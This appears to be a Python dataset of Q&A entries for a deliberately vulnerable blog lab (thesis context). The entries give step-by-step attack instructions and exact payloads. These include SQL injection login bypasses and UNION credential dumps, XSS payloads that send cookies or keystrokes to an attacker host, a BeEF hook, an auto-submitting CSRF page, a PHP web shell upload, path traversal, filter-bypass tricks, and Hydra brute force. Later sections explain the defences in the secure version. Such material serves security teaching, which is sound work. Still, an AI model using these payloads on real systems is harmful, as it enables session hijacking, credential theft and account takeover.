    """Step 1: Capture the login response that sets connect.sid. Step 2: Right-click > Send to Sequencer. Step 3: Select the connect.sid token and Start live capture. Step 4: Burp gathers thousands of tokens and runs randomness tests. express-session uses a cryptographically strong random id, so Sequencer reports high entropy — meaning you cannot predict another user's session. Low entropy would enable session-prediction attacks."""),
  q("View Post","How do I hand a Burp request to SQLMap?",
    """Step 1: In HTTP history find the injectable request, for example GET /posts/1 (the id is concatenated). Step 2: Right-click > Copy to file as req.txt. Step 3: Run sqlmap -r req.txt -p id --dbms=sqlite --batch. This gives SQLMap the exact request with your real session cookie, so it tests the authenticated endpoint without you re-supplying headers — the fastest bridge from manual discovery to automated exploitation."""),
  q("Edit Profile","How do I generate a CSRF proof-of-concept with Burp?",
    """Step 1: Capture POST /profile/admin/edit. Step 2: Right-click > Engagement tools > Generate CSRF PoC (Burp Pro). Step 3: Burp outputs an HTML page with a hidden auto-submitting form targeting /profile/admin/edit with the email and password fields. Step 4: Host it and lure a logged-in admin to open it — their browser submits with their cookie and the account changes. The vulnerable app has no CSRF token, so the forged request succeeds."""),
  q("Search Page","What does Burp Comparer help me find here?",
    """Comparer diffs two responses word-by-word or byte-by-byte. Use it for blind injection: compare the response for keyword=test%' AND 1=1-- - against keyword=test%' AND 1=2-- - and it highlights the changed row count. It also exposes user enumeration on register — compare the response for an existing username versus a new one to see the wording that leaks which accounts exist."""),
  q("Login Page","What is Burp Proxy intercept used for versus HTTP history?",
    """Intercept pauses a request mid-flight so you can edit it before it reaches the server — use it to change one login attempt's username to admin'-- by hand. HTTP history is a passive log of everything that already passed through — use it to find endpoints and send them to Repeater or Intruder. Beginners should keep Intercept OFF (it pauses every image) and work from HTTP history, enabling Intercept only for a targeted request."""),
]

ZAP_DEEP = [
  q("Dashboard","How do I run an OWASP ZAP passive scan on this app?",
    """Passive scanning is automatic and safe — it only reads traffic you generate. Step 1: Use the ZAP browser (or set ZAP as your proxy). Step 2: Log in and click through every page: dashboard, search, posts, profile, upload. Step 3: ZAP flags issues without attacking: missing Content-Security-Policy, cookie without HttpOnly, X-Powered-By disclosure. Step 4: Read the Alerts tab. Passive scanning will not find SQL injection (that needs active scanning) but instantly catches the missing headers."""),
  q("Search Page","How do I active-scan the search parameter with ZAP?",
    """Active scanning sends real payloads — only on your own lab. Step 1: Browse to /search?keyword=test through ZAP so it appears in the Sites tree. Step 2: Right-click the request > Attack > Active Scan. Step 3: ZAP fires SQL injection and XSS payloads at the keyword parameter. Step 4: Watch Alerts — it raises SQL Injection (High) and Cross Site Scripting (Reflected) on keyword. Step 5: Click an alert to see the exact payload and matched evidence."""),
  q("Dashboard","How do I use the ZAP spider to map this app?",
    """The spider crawls links to discover pages. Right-click the site > Attack > Spider. ZAP follows links from the dashboard and builds the URL tree. Because most pages are behind login, first set up authentication or seed ZAP with your connect.sid so the spider reaches /search, /profile, /upload. For JavaScript-heavy pages use the AJAX Spider. The resulting map is what you then feed into the active scanner."""),
  q("Search Page","How do I configure ZAP to scan pages that require login?",
    """Step 1: Create a Context and add http://localhost:3001. Step 2: Set Authentication to Form-based with login URL /login and parameters username and password. Step 3: Define a logged-in indicator (text like 'Logout' that only appears when authenticated). Step 4: Add a User with valid credentials such as raul / password123. Step 5: Run the scan as that user. Now the spider and active scanner reach authenticated pages instead of bouncing to the login screen."""),
  q("Search Page","How do I fuzz the keyword parameter with the ZAP fuzzer?",
    """Step 1: Find GET /search?keyword=test in History. Step 2: Right-click > Fuzz. Step 3: Highlight the value test and Add it as the fuzz location. Step 4: Add a payload set — the built-in XSS or SQL Injection file, or your own list. Step 5: Start Fuzzer and sort results by size or status; payloads that change the output (extra rows, reflected script) reveal the vulnerability. The Fuzzer is more controllable than the active scanner for one specific parameter."""),
  q("Dashboard","What is the ZAP HUD and how do I enable it?",
    """The HUD (Heads-Up Display) overlays ZAP controls directly on the page in your browser, so you do not need the desktop UI. Enable it with the HUD toolbar button, then launch a browser from ZAP. As you browse, the HUD shows alert counts in the page margins, lets you toggle attack mode, and fire a scan with one click — the friendliest way to demo scanning live during a thesis defense without juggling windows."""),
  q("Dashboard","What is the difference between ZAP passive and active scanning?",
    """Passive scanning only observes traffic you generate — zero payloads, completely safe, finds missing headers, insecure cookies, and information disclosure. Active scanning sends thousands of crafted payloads (SQLi, XSS, traversal) to every parameter, which can create junk data or errors — so only run it on your own app. On this lab, passive scanning catches the missing CSP and HttpOnly; active scanning confirms the SQL injection and reflected XSS."""),
  q("File Gallery","How do I use ZAP to find path traversal in the file features?",
    """Step 1: Browse the upload and gallery pages through ZAP. Step 2: Active-scan the file/gallery request. Step 3: ZAP tries traversal payloads like ../../../../etc/passwd in path parameters. Step 4: Check Alerts for Path Traversal, or fuzz the filename manually with a traversal wordlist. A response returning contents outside the uploads directory confirms it. The secure version blocks this with a UUID filename and a resolved-path check."""),
  q("Dashboard","How do I generate a ZAP report for my thesis?",
    """After scanning, go to Report > Generate Report and choose the Traditional HTML or the modern Risk report. ZAP lists every alert by risk (High/Medium/Low/Informational) with the URL, payload, evidence, and remediation. Export HTML or PDF and include it as an appendix showing the vulnerable and secure scans side by side — strong evidence that your fixes actually removed the findings."""),
]

PAYLOAD_LIB = [
  q("Login Page","Give me every SQL injection payload that bypasses this login.",
    """The query is SELECT * FROM users WHERE username='IN' AND password='IN'. Put any of these in the USERNAME field with anything as the password: admin'--  (log in as admin, comment out the password check). admin' OR '1'='1'--  (same idea). ' OR 1=1--  (logs in as the first user, admin id 1). ' OR role='admin'--  (force an admin row). admin'/*  (block-comment variant). Each works because the apostrophe closes the username string and -- or /* removes the password check."""),
  q("Login Page","What is the exact payload to log in as admin without the password?",
    """In the USERNAME field type:  admin'--  and put anything in the password (even a space). The query becomes SELECT * FROM users WHERE username='admin'--' AND password='x'. The -- turns the password check into a comment, so SQLite returns the admin row (id 1, role admin) and you are logged in with full access to /admin. This is the single most important payload to demo on the login page."""),
  q("Login Page","How do I log in as a specific user like luca with SQL injection?",
    """Target the account by name. In the USERNAME field type:  luca'--  with any password. The query becomes SELECT * FROM users WHERE username='luca'--' AND password='x', returning luca's row (id 3) so you log in as luca without knowing 'qwerty'. Swap luca for raul or admin to impersonate any account. This proves an attacker does not need to crack passwords — they select the victim directly."""),
  q("Search Page","What is the exact UNION payload to dump passwords on the search page?",
    """The search shows 7 columns (posts.id, user_id, title, content, created_at, updated_at, username). In the search box type:  test%' UNION SELECT 1,2,username,password,5,6,7 FROM users-- -  The username appears where the post title normally shows and the password where the content shows. You will see admin/admin123, raul/password123, luca/qwerty listed like blog posts. The %' closes the LIKE clause; -- - comments out the trailing %'."""),
  q("Search Page","How do I find the number of columns to UNION on the search page?",
    """Probe with ORDER BY. In the search box: test%' ORDER BY 7-- - returns results (7 is valid), while test%' ORDER BY 8-- - throws a 500 'no such column'. So there are 7 columns. Then test%' UNION SELECT 1,2,3,4,5,6,7-- - shows which numbers render (3 and 4 — the title and content positions). Put your data sub-selects in those visible positions."""),
  q("Search Page","How do I list all database tables from the search page?",
    """Query the SQLite catalog. In the search box: test%' UNION SELECT 1,2,name,sql,5,6,7 FROM sqlite_master WHERE type='table'-- -  The table name shows in the title position and its full CREATE statement in the content position. You will see users, posts, comments, sessions, and files_metadata with their definitions — the entire schema exposed through one search box, telling you exactly what to dump next."""),
  q("New Post","Give me stored XSS payloads to use in a post.",
    """Post content renders raw with <%- post.content %>, so any of these stored in a post run for every viewer: <script>alert(document.cookie)</script> (proof of concept). <img src=x onerror="alert(document.cookie)"> (fires with no script tag). <svg onload=alert(1)> (short, dodges naive script filters). Cookie theft: <script>new Image().src='http://attacker/c?'+document.cookie</script>. Create a post with the payload as the content; every viewer of the dashboard or post triggers it."""),
  q("View Post","Give me a stored XSS payload for the comment box.",
    """Comments render raw with <%- comment.comment %> on the post view. Submit a comment containing <script>fetch('http://attacker/c?'+document.cookie)</script> or the no-script variant <img src=x onerror=fetch('http://attacker/c?'+document.cookie)>. Every user who opens that post executes it and their session cookie is sent to your server. Because the vulnerable cookie is not HttpOnly, JavaScript can read it — a full session-hijack primitive."""),
  q("Search Page","What is the exact reflected XSS payload for the search page?",
    """The keyword is reflected raw into both the input value and the 'Results for' heading. Visit http://localhost:3001/search?keyword=<script>alert(document.cookie)</script> and the script runs. To break out of the input value attribute use "><script>alert(1)</script>. For cookie theft, send a victim http://localhost:3001/search?keyword=<script>location='http://attacker/c?'+document.cookie</script> — when a logged-in user clicks it, their cookie lands on your server. URL-encode it to make the link look clean."""),
  q("New Post","Give me an XSS payload that steals the session and sends it to me.",
    """Because the cookie is not HttpOnly, store this as a post body: <script>new Image().src='http://YOUR_SERVER/steal?c='+encodeURIComponent(document.cookie)</script>. encodeURIComponent keeps the cookie's semicolons and spaces from breaking the URL. Run any listener (netcat or a small Flask route) at YOUR_SERVER to log incoming c= values, then paste the cookie into your browser's connect.sid to take over the victim's session — the highest-impact XSS demo on the app."""),
  q("New Post","What is a BeEF hook and how would I deliver it via XSS here?",
    """BeEF (Browser Exploitation Framework) turns XSS into live browser control. Start BeEF, copy its hook URL, then store this as a post body: <script src="http://BEEF_HOST:3000/hook.js"></script>. Every user who views the post is hooked into your BeEF panel, where you can read their pages, fire fake prompts, redirect them, or pivot further. It is the most dramatic way to show that stored XSS is full client compromise, not just an alert box."""),
  q("New Post","Give me a keylogger XSS payload for a post.",
    """Store this as the post content (rendered raw with <%- %>): <script>document.onkeypress=function(e){new Image().src='http://attacker/k?'+e.key}</script>. Every keystroke any viewer types on that page is sent to your server one character at a time. It shows that stored XSS can silently harvest data far beyond cookies. The secure version's CSP blocks the inline script, so the keylogger never runs there."""),
  q("New Post","What is a polyglot XSS payload and why is it useful?",
    """A polyglot fires across many contexts (inside an attribute, a script block, plain HTML) without you knowing exactly how the input is reflected. A simple multi-context one: javascript:/*--></title></style></textarea></script><svg/onload=alert()>. You drop it in once and it triggers wherever it lands. On this app the basic <img src=x onerror=alert(1)> is enough, but polyglots matter when testing filters where you cannot see the surrounding HTML."""),
  q("Edit Profile","Give me a working CSRF HTML page to change the admin's email.",
    """Host this and get a logged-in admin to open it — no token is required on the vulnerable app:\n<form action="http://localhost:3001/profile/admin/edit" method="POST" id="x">\n  <input name="email" value="attacker@evil.com">\n  <input name="password" value="">\n</form>\n<script>document.getElementById('x').submit()</script>\nThe victim's browser auto-submits with their session cookie attached and the server updates admin's email. Then trigger a password reset to that email to seize the account."""),
  q("Edit Profile","How do I CSRF a password change on this app?",
    """POST /profile/:username/edit accepts a password field with no CSRF token. Build an auto-submitting form targeting the victim's own username (CSRF acts as them): action="http://localhost:3001/profile/raul/edit" with input name="password" value="hacked123". When raul (logged in) opens your page, the form submits with his cookie and his password becomes hacked123 — you now log in as raul. Because the app also lets you target other usernames, an admin victim can have any account changed."""),
  q("Edit Profile","What are the exact steps to exploit IDOR on profiles here?",
    """IDOR is by username in the URL. Step 1: Log in as raul (password123). Step 2: Visit your own /profile/raul — normal. Step 3: Change the URL to /profile/admin — you now see admin's email, which should be private. Step 4: Open /profile/admin/edit — the edit form loads though you are not admin. Step 5: Submit via POST /profile/admin/edit with a new email/password. The server never checks ownership, so you just modified the admin account as a regular user."""),
  q("Admin Panel","How do I reach the admin panel as a normal user?",
    """The /admin route checks isAuthenticated but not isAdmin, so any logged-in user reaches it. Step 1: Log in as raul or luca. Step 2: Browse directly to http://localhost:3001/admin. Step 3: The full panel loads, listing every user with email and role plus all posts. This is broken access control (CWE-284): authentication is verified but authorization is not. The secure version adds a requireAdmin check that returns 403 for non-admins."""),
  q("File Upload","What files should I try uploading to exploit this app?",
    """The upload keeps the original filename and applies no type or size filter. Try shell.php containing <?php system($_GET['c']); ?> (flagged as dangerous, lands at /uploads/shell.php). A traversal name like ../../evil.txt to escape the uploads folder. An SVG with an embedded <script> (XSS if opened directly). A double extension shell.php.jpg. Honest caveat: this Node app does not execute PHP, so the web shell will not run here — but accepting and web-exposing an executable-typed file is the vulnerability the lab demonstrates."""),
  q("File Upload","How does the path traversal in the upload work exactly?",
    """multer saves the file using file.originalname unchanged into uploads/. If the filename contains ../, the file is written outside uploads/. In Burp, capture POST /upload and edit the multipart filename field to ../../pwned.txt before forwarding — the file lands two directories up, where it can overwrite app files or sit in a served location. The secure version discards the original name and generates a random UUID, so traversal characters never reach the filesystem path."""),
  q("File Upload","How do I bypass a file-type filter in general?",
    """Techniques to know (the vulnerable app has no filter, so these target the secure version and real apps): double extension shell.php.jpg; null byte shell.php%00.jpg on old stacks; case variation .pHp; alternate executable extensions .phtml or .php5; MIME spoofing — set Content-Type: image/jpeg while the body is code; magic-byte prefix — start the file with GIF89a then your code. The secure version defeats all of these by checking real magic bytes AND an extension allowlist AND renaming to a UUID."""),
  q("Search Page","How do I bypass a basic keyword filter on SQL injection?",
    """For practice (the vulnerable app has no filter): if UNION or spaces are stripped, use inline comments to split keywords UNI/**/ON SE/**/LECT; replace spaces with /**/ or %09 (tab); randomise case uNiOn sElEcT to dodge case-sensitive blacklists; URL- or double-URL-encode characters like %2553 for S. SQLMap's --tamper scripts automate these. The real lesson: blacklists are bypassable, which is why parameterized queries — not filtering — are the only reliable fix."""),
  q("View Post","How do I exploit SQL injection in the post id parameter step by step?",
    """getPostById runs WHERE posts.id = INPUT with no quotes, so this is numeric injection. Step 1: Visit /posts/2 normally. Step 2: Visit /posts/2-1 — if it shows post 1, the id is evaluated as math, confirming injection. Step 3: Build a 7-column UNION: /posts/-1 UNION SELECT 1,2,username,password,5,6,7 FROM users-- - (URL-encoded). Step 4: The page renders a 'post' whose title is a username and body is a password. No apostrophe is needed because the id is unquoted."""),
]

MANUAL_TESTS = [
  q("Login Page","How do I test the login SQL injection with curl?",
    """Run: curl -i -X POST http://localhost:3001/login -d "username=admin'--&password=x". A successful injection returns HTTP 302 with Location: /dashboard and a Set-Cookie for connect.sid — that redirect proves you authenticated as admin. A failed login returns HTTP 200 containing 'Invalid username or password'. Reuse the cookie: curl http://localhost:3001/admin -b "connect.sid=..." to confirm admin access."""),
  q("Search Page","How do I test the search injection with curl?",
    """Log in first to get a session, then: curl -s -G http://localhost:3001/search --data-urlencode "keyword=test%' UNION SELECT 1,2,username,password,5,6,7 FROM users-- -" -b "connect.sid=YOUR_COOKIE". Grep the HTML for the leaked rows. --data-urlencode lets you paste the raw payload and curl encodes the spaces and quotes. A 500 with a SQL error confirms the parameter is injectable even before the full UNION."""),
  q("Search Page","How can I confirm a parameter is injectable in one request?",
    """Send a single quote and watch for an error: curl -s -G http://localhost:3001/search --data-urlencode "keyword='" -b "connect.sid=..." | grep -i error. If you get 'Search error: SQLITE_ERROR: unrecognized token' or a 500, the input reaches the SQL engine unescaped — injectable. A secure app returns a normal empty result with no error. The single-quote test is the fastest manual check for SQL injection on any parameter."""),
  q("View Post","How do I test SQL injection in the post id URL?",
    """getPostById concatenates the id numerically (WHERE posts.id = INPUT). Visit /posts/1 (works), then /posts/1-1 — if the result changes, the id is evaluated as math, proving injection. Then /posts/-1 UNION SELECT 1,2,username,password,5,6,7 FROM users-- - (URL-encoded) dumps a credential as a post. Because the id is unquoted you inject directly, no apostrophe — numeric injection, distinct from the string injection on login and search."""),
  q("New Post","How do I manually verify stored XSS step by step?",
    """Step 1: Log in. Step 2: Go to /posts/create and set the content to <script>alert('xss-'+document.cookie)</script>. Step 3: Submit — you are redirected to the post view and the alert fires because content renders with <%- %>. Step 4: Open the dashboard in another browser logged in as a different user — the alert fires for them too, proving it is stored and affects all viewers. The CVSS badge should record a stored_xss_post exploit."""),
  q("Edit Profile","How do I manually verify the IDOR end to end?",
    """Step 1: Log in as luca (qwerty). Step 2: curl -s http://localhost:3001/profile/admin -b "connect.sid=LUCA_COOKIE" — you see admin@example.com, which luca should not. Step 3: curl -i -X POST http://localhost:3001/profile/admin/edit -d "email=pwned@evil.com&password=" -b "connect.sid=LUCA_COOKIE". Step 4: A 302 redirect means luca just changed the admin's email. Re-fetch /profile/admin to confirm. The server performed the write with zero ownership checks."""),
  q("File Upload","How do I test the unrestricted upload with curl?",
    """Run: curl -i -X POST http://localhost:3001/upload -b "connect.sid=..." -F "file=@shell.php". The success response names the file and it becomes reachable at http://localhost:3001/uploads/shell.php. Verify: curl http://localhost:3001/uploads/shell.php returns the raw contents (Node serves it statically; it does not execute PHP). The vulnerability is that an executable-typed file was accepted and is web-accessible — the secure version rejects non-image types and renames the file."""),
  q("Login Page","How do I brute force this login with Hydra?",
    """Hydra automates HTTP form brute forcing: hydra -l admin -P rockyou.txt localhost -s 3001 http-post-form "/login:username=^USER^&password=^PASS^:Invalid username or password". The trailing string is the failure marker — Hydra knows a try failed when the response contains 'Invalid username or password'. The vulnerable app has no rate limiting so Hydra runs full speed; against the secure app it hits the 429 limit after 5 tries and stalls."""),
  q("Login Page","How does boolean-based blind SQL injection work on the login?",
    """When a page shows only success/fail, you ask the database true/false questions. Log in as admin' AND substr(password,1,1)='a'-- with any password: a redirect to /dashboard means the first character of admin's password is 'a'; 'Invalid' means it is not. Repeat per position and per character to reconstruct the password. It is slow by hand and SQLMap automates it. Here it is unnecessary (UNION dumps the password directly) but it is the technique for when output is hidden."""),
  q("Dashboard","Walk me through stealing a session cookie end to end on this app.",
    """Step 1: Store XSS in a post: <script>new Image().src='http://attacker/c?'+document.cookie</script>. Step 2: A logged-in victim (say admin) opens the post. Step 3: Their browser requests your URL with their connect.sid in the query — you capture it from your server log. Step 4: In DevTools > Application > Cookies, set connect.sid to the stolen value for localhost:3001. Step 5: Refresh — you are now admin without a password. It works because the vulnerable cookie is not HttpOnly, so JavaScript can read it."""),
]

SECURE_WHY_BLOCKED = [
  q("Login Page","Why is the SQL injection admin'-- not working on the secure version?",
    """Because the secure login uses a parameterized query: db.get('SELECT * FROM users WHERE username = ? AND password = ?', [username, password]). The ? placeholders send your input to SQLite as pure data, never as SQL code. So admin'-- is treated as a literal username — the database looks for a user named exactly admin'-- finds none, and returns 'Invalid username or password'. The apostrophe cannot close a string because the query structure was fixed before your input was added."""),
  q("Search Page","Why can't I do UNION injection on the secure search?",
    """The secure search parameterizes the LIKE clause: WHERE title LIKE ? with the parameter bound as '%'+keyword+'%' data. Your UNION SELECT text becomes part of the search string, so the app literally searches posts for the words 'UNION SELECT ...' and returns nothing. The query plan is fixed and your input can never add a second SELECT — which is why the exact payload that dumps passwords on the vulnerable app returns an empty list on the secure one."""),
  q("New Post","Why doesn't my XSS payload execute on the secure version?",
    """Two layers stop it. First, the secure version sanitizes input with DOMPurify before saving, stripping <script>, onerror, and other dangerous markup, so the stored content is already neutralized. Second, even if something slips through, Helmet sets a Content-Security-Policy that allows scripts only from the same origin and blocks inline scripts, so the browser refuses to run an injected <script>. The vulnerable app has neither, which is why the same payload runs there but is inert here."""),
  q("Search Page","Why is reflected XSS blocked on the secure search page?",
    """The secure version escapes output — it renders the keyword with the escaping tag <%= keyword %> (or sanitizes it), so < becomes &lt; and the browser shows your payload as text instead of running it. On top of that, the Helmet Content-Security-Policy blocks inline script execution. So /search?keyword=<script>alert(1)</script> displays the literal characters in the results heading rather than popping an alert."""),
  q("Edit Profile","Why does my CSRF attack fail on the secure version?",
    """The secure version uses CSRF tokens (csurf) and a SameSite cookie. Every form includes a hidden _csrf value tied to your session, and POST /profile/:username/edit rejects any request without the matching token with 403 Forbidden. Your forged page on another origin cannot read the token (same-origin policy blocks it), so it cannot include it. The SameSite=Strict cookie is a second layer — the browser will not even send the session cookie on a cross-site POST."""),
  q("Edit Profile","Why can't I access another user's profile on the secure version?",
    """The secure version adds an ownership check: before showing or editing a profile it compares the logged-in user's id with the requested account and returns 403 Forbidden if they differ. So as luca, requesting /profile/admin/edit is rejected server-side no matter how you craft the URL. The fix pattern is always fetch the resource, then verify the current user owns it before reading or writing — authorization, not just authentication."""),
  q("Admin Panel","Why can't a normal user reach the admin panel on the secure version?",
    """The secure /admin route is protected by a requireAdmin middleware in addition to requireLogin. It checks req.session.role === 'admin' and returns 403 Forbidden otherwise, so logging in as raul and browsing to /admin is denied. The vulnerable version only used isAuthenticated, which proves you are logged in but never that you are an admin — authentication without authorization, the root of broken access control (CWE-284)."""),
  q("File Upload","Why is my malicious upload rejected on the secure version?",
    """Four checks run. 1) Extension allowlist — only .jpg, .jpeg, .png, .gif, .pdf are accepted, so shell.php is rejected. 2) Magic-byte/MIME verification — the real bytes must match an allowed type, so renaming shell.php to shell.jpg fails because the content is not an image. 3) Size limit — files over 5MB are refused. 4) UUID rename — the stored name is a random UUID, so path-traversal characters in your original name never touch the filesystem path. Your web shell fails at the first check."""),
  q("Login Page","Why can't I brute force the secure login?",
    """The secure version uses express-rate-limit, allowing only 5 attempts per 15 minutes per IP. After 5 wrong tries you get 429 Too Many Requests, so a wordlist of millions is impractical. Passwords are also bcrypt-hashed, so even a database leak does not reveal them. The vulnerable app has no limit and plaintext passwords, which is why Burp Intruder and Hydra rip through it instantly but stall on the secure one."""),
  q("Login Page","Why are passwords safe in the secure version even if the database leaks?",
    """The secure version hashes every password with bcrypt at cost factor 12. A stolen database shows only 60-character hashes like $2b$12$..., not real passwords. bcrypt is deliberately slow and salts each hash uniquely, so rainbow tables are useless and brute forcing each hash takes enormous time. In the vulnerable app passwords sit in plaintext (admin123, qwerty), so one SELECT exposes every credential — exactly what the SQL injection demo shows."""),
  q("Dashboard","Why does the secure version have security headers and the vulnerable one doesn't?",
    """The secure version mounts Helmet, which sets protective headers: Content-Security-Policy (blocks inline/injected scripts), X-Content-Type-Options: nosniff (stops MIME confusion), Strict-Transport-Security (forces HTTPS), and removes X-Powered-By so the framework is not advertised. The vulnerable app mounts none, so responses leak X-Powered-By: Express and run any script. Confirm with curl -I http://localhost:3001 versus the secure port and compare the header lists."""),
  q("Edit Profile","Why is changing another user's password blocked on the secure app but not here?",
    """On the vulnerable app POST /profile/:username/edit looks up the account by the URL username and writes to it with no check, so anyone can change anyone. The secure app first verifies req.session.userId matches the target account's id (ownership) AND requires a valid CSRF token; a mismatch returns 403 before any write. So the same request that changes admin's password as luca on port 3001 is rejected on port 3002 — the write never reaches the database."""),
]

APP_FEATURES = [
  q("Dashboard","How does the exploit log on this app work?",
    """The exploit log (the CVSS dashboard badge) records each successful exploit in your session. Server-side, routes call recordExploit(...) when they detect an attack — the login route fires sql_injection_login when SQL metacharacters authenticate you, the upload route fires unrestricted_file_upload for a dangerous extension, and the profile route fires idor_modify_profile when you edit someone else's account. Click the floating badge to see each exploit, the page, the payload, and its CVSS severity — a live scoreboard of what you have actually attacked."""),
  q("Dashboard","Which exploits does the CVSS badge detect and score?",
    """It detects and rates: SQL injection on login (CVSS 9.8), stored XSS in a post or comment (8.8), reflected XSS on search, unrestricted file upload of a dangerous extension (9.8), reaching /admin as a non-admin — broken access control (9.1, CWE-284), and IDOR on viewing or editing another user's profile (7.5). Each detection is wired into the route that handles the action, so the score updates the moment your attack succeeds, not just when you try it."""),
  q("Login Page","What accounts can I use to test this app?",
    """Three seeded accounts, all plaintext: admin / admin123 (id 1, role admin — for admin-panel and privilege tests), raul / password123 (id 2, regular user), luca / qwerty (id 3, regular user). Use raul and luca to test IDOR against each other and against admin. There is also a guest login button that starts a read-only session without credentials — handy for demoing reflected XSS or the search injection without a real account."""),
  q("Dashboard","What is the difference between the vulnerable and secure versions of this app?",
    """They are the same blog app with opposite security postures. Vulnerable (port 3001): string-concatenated SQL, raw <%- %> output, no CSRF tokens, no rate limiting, plaintext passwords, IDOR everywhere, unrestricted uploads, no security headers. Secure (port 3002): parameterized queries, DOMPurify + CSP, csurf tokens + SameSite cookies, express-rate-limit, bcrypt hashing, server-side ownership checks, an extension+MIME+UUID upload pipeline, and Helmet headers. Running the same payload against both is the core teaching demo — it works on 3001 and fails on 3002."""),
  q("Edit Profile","What is the full CSRF attack chain to take over an account here?",
    """Step 1: Identify the unprotected POST /profile/:username/edit (no CSRF token). Step 2: Build an auto-submitting form that sets the victim's email to one you control. Step 3: Host it and lure a logged-in victim to the page. Step 4: Their browser submits with their cookie and the email changes silently. Step 5: Use 'forgot password' to that attacker email to receive a reset and seize the account. CSRF plus a weak reset flow turns a hidden form into full account takeover."""),
  q("Dashboard","How should I document these exploits for my thesis?",
    """For each vulnerability capture: 1) the page and endpoint, 2) the exact payload or request, 3) a screenshot of the result (leaked data, alert box, admin panel), 4) the CVSS score and CWE id, 5) the matching secure-version behavior that blocks it, and 6) the code diff that fixes it. Run an OWASP ZAP report against both versions as an appendix. Showing the same payload working on port 3001 and failing on port 3002 is the strongest evidence your secure implementation mitigates the issue."""),
]

BRUTE_VERIFIED = [
  q("Login Page","Give me a brute force command that shows the difference between the vulnerable and secure versions.",
    """Run this loop against each port and watch the HTTP status code:\nfor i in $(seq 1 8); do curl -s -o /dev/null -w "%{http_code}\\n" -X POST http://localhost:3001/login -d "username=admin&password=wrong$i"; done\nVulnerable (3001): every attempt returns 200 — unlimited tries, no blocking. Secure (3002): change the port to 3002 and every attempt returns 403 Forbidden, because the secure login requires a CSRF token your script does not send, so csurf rejects the request before the password is even checked. Same command, two completely different outcomes."""),
  q("Login Page","Why does the brute force return 200 on the vulnerable version but 403 on the secure one?",
    """On the vulnerable app, POST /login takes username and password with no CSRF token and no rate limit, so every wrong attempt returns 200 (the login page with an error) and you can try forever. On the secure app the csurf middleware requires a valid _csrf token on every POST; a scripted brute force does not include one, so the request is rejected with 403 Forbidden before the password is checked. The 403 appears from the very first attempt — that is how you know it is CSRF protection, not the rate limiter."""),
  q("Login Page","What happens if I scrape the CSRF token and then brute force the secure login?",
    """You hit the second layer of defense. If your script first GETs /login, extracts the hidden _csrf token and the session cookie, then includes them in each POST, the CSRF check passes — but express-rate-limit allows only 5 attempts per 15 minutes. So attempts 1-5 return 200 and the 6th onward return 429 Too Many Requests. The secure login has defense in depth: CSRF tokens stop naive scripts (403), and rate limiting stops token-aware ones (429). The vulnerable app has neither, so it just keeps returning 200."""),
  q("Login Page","Show me the exact tested brute-force commands and output for both versions.",
    """Naive brute force (no CSRF token):\nfor i in $(seq 1 8); do curl -s -o /dev/null -w "%{http_code}\\n" -X POST http://localhost:PORT/login -d "username=admin&password=wrong$i"; done\nOn 3001 every line is 200 (unlimited). On 3002 every line is 403 — csurf blocks the tokenless POST.\nToken-aware brute force on the secure app: GET /login, scrape _csrf and the cookie into a cookie jar, then POST with --data-urlencode "_csrf=TOKEN" and -b/-c the jar. Now attempts 1-5 return 200 and attempt 6+ returns 429 (rate limit). Two walls in order: 403 then 429."""),
  q("Login Page","Why is the 403 from CSRF and not from the rate limiter on the secure login?",
    """Timing tells you. The rate limiter (express-rate-limit, max 5 per 15 min) only triggers after the 6th attempt and returns 429. But the secure brute force returns 403 on attempt number one — before any limit could be reached. That early 403 is the csurf middleware rejecting a POST with no valid _csrf token. Both protections are active: CSRF is checked first (so a tokenless script never even reaches the password logic), and the rate limit is the backstop for a script that does send a valid token."""),
  q("Login Page","Give me an easy curl command that triggers the rate limiter (429) on the secure login.",
    """This mirrors a manual browser brute force, where the login form already carries a CSRF token. One-liner — scrape the token and cookie, then loop:\njar=$(mktemp); tok=$(curl -s -c "$jar" http://localhost:3002/login | grep -o '_csrf[^>]*value="[^"]*"' | grep -o 'value="[^"]*"' | cut -d'"' -f2); for i in $(seq 1 8); do curl -s -o /dev/null -w "%{http_code}\\n" -b "$jar" -c "$jar" -X POST http://localhost:3002/login --data-urlencode "_csrf=$tok" --data-urlencode "username=admin" --data-urlencode "password=wrong$i"; done\nWithin a fresh 15-minute window the first 5 attempts return 200 and the rest return 429 Too Many Requests. If you tested recently you will see 429 right away until the window resets (it is keyed per IP). Drop the _csrf parameter and the same request returns 403 instead — that is the CSRF wall in front of the rate limiter."""),
]

PAGE_OVERVIEW = [
  q("Login Page","What vulnerabilities are on this page?",
    "The login page has: SQL injection in the username field (input is concatenated into the query, so admin'-- bypasses the password check), no rate limiting (brute force is possible), passwords stored in plaintext, verbose database error messages, no CSRF token, and the session is not regenerated after login (session fixation). The secure version uses parameterized queries, bcrypt, rate limiting, CSRF tokens and a fresh session."),
  q("Login Page","What payload can I use on this page?",
    "Type  admin'--  in the USERNAME field and anything as the password. The query becomes SELECT * FROM users WHERE username='admin'--' AND password='x'; the -- comments out the password check, so SQLite returns the admin row and you are logged in as admin (id 1) without the real password."),

  q("Register Page","What vulnerabilities are on this page?",
    "The registration page allows username enumeration (a different message appears when a username already exists, revealing valid accounts), has no CSRF token, performs no input validation (empty or 1-character values are accepted), and stores the password in plaintext. The secure version returns a generic message, adds a CSRF token, validates input and hashes with bcrypt."),
  q("Register Page","What payload can I use on this page?",
    "There is no injection payload here — the exploit is username enumeration. Register names like admin, raul or luca: a 'username already exists' response confirms the account exists, letting you build a list of valid usernames to attack elsewhere."),

  q("Dashboard","What vulnerabilities are on this page?",
    "The dashboard lists every post and renders post content with the raw EJS tag <%- post.content %>, with no sanitization. So any stored XSS placed in a post executes here in the browser of every user who views the dashboard — this is where stored XSS payloads fire. The secure version sanitizes content with DOMPurify and sets a Content-Security-Policy."),
  q("Dashboard","What payload can I use on this page?",
    "Stored XSS reaches the dashboard. Create a post whose content is <script>alert(document.cookie)</script> or <img src=x onerror=alert(document.cookie)>. When anyone opens the dashboard the post is rendered as raw HTML and the script runs in their browser."),

  q("Search Page","What vulnerabilities are on this page?",
    "The search page is vulnerable to SQL injection on the keyword parameter (it is concatenated into a LIKE clause and the result set has 7 columns, so a UNION can dump other tables) and to reflected XSS (the keyword is echoed into the results page without escaping). The secure version parameterizes the query and escapes output."),
  q("Search Page","What payload can I use on this page?",
    "For SQL injection, search:  test%' UNION SELECT 1,2,username,password,5,6,7 FROM users-- -  — usernames and passwords appear as post titles and content. For reflected XSS, visit /search?keyword=<script>alert(1)</script> and the script runs."),

  q("New Post","What vulnerabilities are on this page?",
